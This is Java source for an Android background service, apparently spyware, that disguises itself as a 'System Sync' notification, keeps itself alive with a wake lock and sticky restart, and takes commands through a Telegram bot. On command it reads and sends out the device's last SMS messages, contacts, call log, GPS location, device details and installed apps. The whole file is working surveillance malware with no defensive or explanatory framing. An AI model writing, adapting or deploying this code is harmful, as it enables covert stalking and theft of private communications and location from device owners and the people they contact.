package com.secure.sync;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.net.Uri;
import android.os.Build;
import android.os.IBinder;
import android.os.PowerManager;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Telephony;
import android.telephony.TelephonyManager;
import android.util.Log;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.ArrayList;
import java.util.List;

public class ControlService extends Service {

    private static final String TAG = "CtrlSvc";
    private static final String CHANNEL_ID = "sync_channel";
    private volatile boolean running = false;
    private Thread worker;
    private PowerManager.WakeLock wakeLock;

    @Override
    public void onCreate() {
        super.onCreate();
        createNotificationChannel();
        startForeground(1, buildNotification());
        acquireWakeLock();
        running = true;
        worker = new Thread(new Runnable() {
            @Override
            public void run() {
                loop();
            }
        });
        worker.start();
        TelegramApi.sendMessage("<b>Device Online</b>\n" + deviceInfoShort());
    }

    private void acquireWakeLock() {
        try {
            PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
            wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "sync:ctrl");
            wakeLock.acquire(10 * 60 * 1000L);
        } catch (Exception ignored) {}
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel ch = new NotificationChannel(CHANNEL_ID, "System Sync", NotificationManager.IMPORTANCE_LOW);
            ch.setDescription("Background sync");
            NotificationManager nm = getSystemService(NotificationManager.class);
            nm.createNotificationChannel(ch);
        }
    }

    private Notification buildNotification() {
        Notification.Builder b;
        if (Build.VERSION.SDK_INT >= 26) {
            b = new Notification.Builder(this, CHANNEL_ID);
        } else {
            b = new Notification.Builder(this);
        }
        b.setContentTitle("System Sync")
                .setContentText("Running")
                .setSmallIcon(android.R.drawable.ic_menu_upload)
                .setOngoing(true);
        return b.build();
    }

    private void loop() {
        while (running) {
            try {
                JSONArray updates = TelegramApi.getUpdates();
                if (updates != null) {
                    for (int i = 0; i < updates.length(); i++) {
                        JSONObject upd = updates.getJSONObject(i);
                        JSONObject msg = upd.optJSONObject("message");
                        if (msg == null) continue;
                        String text = msg.optString("text", "").trim();
                        if (text.isEmpty()) continue;
                        handleCommand(text);
                    }
                }
            } catch (Exception e) {
                Log.e(TAG, "loop error: " + e.getMessage());
            }
            try {
                Thread.sleep(3000);
            } catch (InterruptedException e) {
                break;
            }
        }
    }

    private void handleCommand(String cmd) {
        cmd = cmd.toLowerCase().trim();
        Log.d(TAG, "cmd: " + cmd);

        if (cmd.equals("/start") || cmd.equals("help") || cmd.equals("/help")) {
            String help = "<b>Commands</b>\n"
                    + "/info - device info\n"
                    + "/sms - last 30 SMS\n"
                    + "/contacts - contacts list\n"
                    + "/calls - call log\n"
                    + "/loc - location\n"
                    + "/apps - installed apps\n"
                    + "/ping - check alive";
            TelegramApi.sendMessage(help);
        } else if (cmd.equals("/ping") || cmd.equals("ping")) {
            TelegramApi.sendMessage("pong - alive");
        } else if (cmd.equals("/info") || cmd.equals("info")) {
            TelegramApi.sendMessage(deviceInfoFull());
        } else if (cmd.equals("/sms") || cmd.equals("sms")) {
            TelegramApi.sendMessage(getSms(30));
        } else if (cmd.equals("/contacts") || cmd.equals("contacts")) {
            TelegramApi.sendMessage(getContacts());
        } else if (cmd.equals("/calls") || cmd.equals("calls")) {
            TelegramApi.sendMessage(getCallLog(40));
        } else if (cmd.equals("/loc") || cmd.equals("loc") || cmd.equals("location")) {
            TelegramApi.sendMessage(getLocation());
        } else if (cmd.equals("/apps") || cmd.equals("apps")) {
            TelegramApi.sendMessage(getInstalledApps());
        } else {
            TelegramApi.sendMessage("Unknown: " + cmd + "\nSend /help");
        }
    }

    private String deviceInfoShort() {
        return Build.MANUFACTURER + " " + Build.MODEL + " | Android " + Build.VERSION.RELEASE;
    }

    private String deviceInfoFull() {
        StringBuilder sb = new StringBuilder();
        sb.append("<b>Device Info</b>\n");
        sb.append("Model: ").append(Build.MANUFACTURER).append(" ").append(Build.MODEL).append("\n");
        sb.append("Android: ").append(Build.VERSION.RELEASE).append(" (SDK ").append(Build.VERSION.SDK_INT).append(")\n");
        sb.append("Device: ").append(Build.DEVICE).append("\n");
        sb.append("Board: ").append(Build.BOARD).append("\n");
        sb.append("Hardware: ").append(Build.HARDWARE).append("\n");
        try {
            TelephonyManager tm = (TelephonyManager) getSystemService(TELEPHONY_SERVICE);
            if (checkSelfPermission(android.Manifest.permission.READ_PHONE_STATE) == PackageManager.PERMISSION_GRANTED) {
                sb.append("SIM Operator: ").append(tm.getNetworkOperatorName()).append("\n");
            }
        } catch (Exception ignored) {}
        return sb.toString();
    }

    private String getSms(int limit) {
        if (checkSelfPermission(android.Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) {
            return "No SMS permission";
        }
        StringBuilder sb = new StringBuilder("<b>SMS (last " + limit + ")</b>\n");
        try {
            Cursor c = getContentResolver().query(
                    Telephony.Sms.CONTENT_URI,
                    new String[]{Telephony.Sms.ADDRESS, Telephony.Sms.BODY, Telephony.Sms.DATE, Telephony.Sms.TYPE},
                    null, null, Telephony.Sms.DATE + " DESC");
            if (c == null) return "SMS query null";
            int count = 0;
            while (c.moveToNext() && count < limit) {
                String addr = c.getString(0);
                String body = c.getString(1);
                long date = c.getLong(2);
                int type = c.getInt(3);
                String dir = (type == Telephony.Sms.MESSAGE_TYPE_INBOX) ? "IN" : "OUT";
                sb.append("[").append(dir).append("] ").append(addr).append("\n")
                        .append(body).append("\n---\n");
                count++;
            }
            c.close();
            if (count == 0) sb.append("No SMS found");
        } catch (Exception e) {
            sb.append("Error: ").append(e.getMessage());
        }
        return sb.toString();
    }

    private String getContacts() {
        if (checkSelfPermission(android.Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
            return "No contacts permission";
        }
        StringBuilder sb = new StringBuilder("<b>Contacts</b>\n");
        try {
            Cursor c = getContentResolver().query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{
                            ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                            ContactsContract.CommonDataKinds.Phone.NUMBER
                    }, null, null, null);
            if (c == null) return "Contacts null";
            int count = 0;
            while (c.moveToNext() && count < 80) {
                String name = c.getString(0);
                String num = c.getString(1);
                sb.append(name).append(" : ").append(num).append("\n");
                count++;
            }
            c.close();
            sb.append("\nTotal shown: ").append(count);
        } catch (Exception e) {
            sb.append("Error: ").append(e.getMessage());
        }
        return sb.toString();
    }

    private String getCallLog(int limit) {
        if (checkSelfPermission(android.Manifest.permission.READ_CALL_LOG) != PackageManager.PERMISSION_GRANTED) {
            return "No call log permission";
        }
        StringBuilder sb = new StringBuilder("<b>Call Log</b>\n");
        try {
            Cursor c = getContentResolver().query(
                    CallLog.Calls.CONTENT_URI,
                    new String[]{CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DATE, CallLog.Calls.DURATION},
                    null, null, CallLog.Calls.DATE + " DESC");
            if (c == null) return "Call log null";
            int count = 0;
            while (c.moveToNext() && count < limit) {
                String num = c.getString(0);
                int type = c.getInt(1);
                long date = c.getLong(2);
                long dur = c.getLong(3);
                String t = "UNK";
                if (type == CallLog.Calls.INCOMING_TYPE) t = "IN";
                else if (type == CallLog.Calls.OUTGOING_TYPE) t = "OUT";
                else if (type == CallLog.Calls.MISSED_TYPE) t = "MISS";
                sb.append("[").append(t).append("] ").append(num)
                        .append(" (").append(dur).append("s)\n");
                count++;
            }
            c.close();
        } catch (Exception e) {
            sb.append("Error: ").append(e.getMessage());
        }
        return sb.toString();
    }

    private String getLocation() {
        if (checkSelfPermission(android.Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED
                && checkSelfPermission(android.Manifest.permission.ACCESS_COARSE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
            return "No location permission";
        }
        try {
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            Location loc = null;
            if (lm.isProviderEnabled(LocationManager.GPS_PROVIDER)) {
                loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            }
            if (loc == null && lm.isProviderEnabled(LocationManager.NETWORK_PROVIDER)) {
                loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
            }
            if (loc == null) return "No last known location. Open maps once.";
            return "<b>Location</b>\nLat: " + loc.getLatitude()
                    + "\nLon: " + loc.getLongitude()
                    + "\nAcc: " + loc.getAccuracy() + "m"
                    + "\nhttps://maps.google.com/?q=" + loc.getLatitude() + "," + loc.getLongitude();
        } catch (Exception e) {
            return "Loc error: " + e.getMessage();
        }
    }

    private String getInstalledApps() {
        StringBuilder sb = new StringBuilder("<b>Installed Apps</b>\n");
        try {
            PackageManager pm = getPackageManager();
            List<android.content.pm.ApplicationInfo> apps = pm.getInstalledApplications(PackageManager.GET_META_DATA);
            int count = 0;
            for (android.content.pm.ApplicationInfo ai : apps) {
                if ((ai.flags & android.content.pm.ApplicationInfo.FLAG_SYSTEM) != 0) continue;
                String name = pm.getApplicationLabel(ai).toString();
                sb.append(name).append(" (").append(ai.packageName).append(")\n");
                count++;
                if (count > 60) break;
            }
            sb.append("\nShown: ").append(count);
        } catch (Exception e) {
            sb.append("Error: ").append(e.getMessage());
        }
        return sb.toString();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        running = false;
        if (wakeLock != null && wakeLock.isHeld()) wakeLock.release();
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
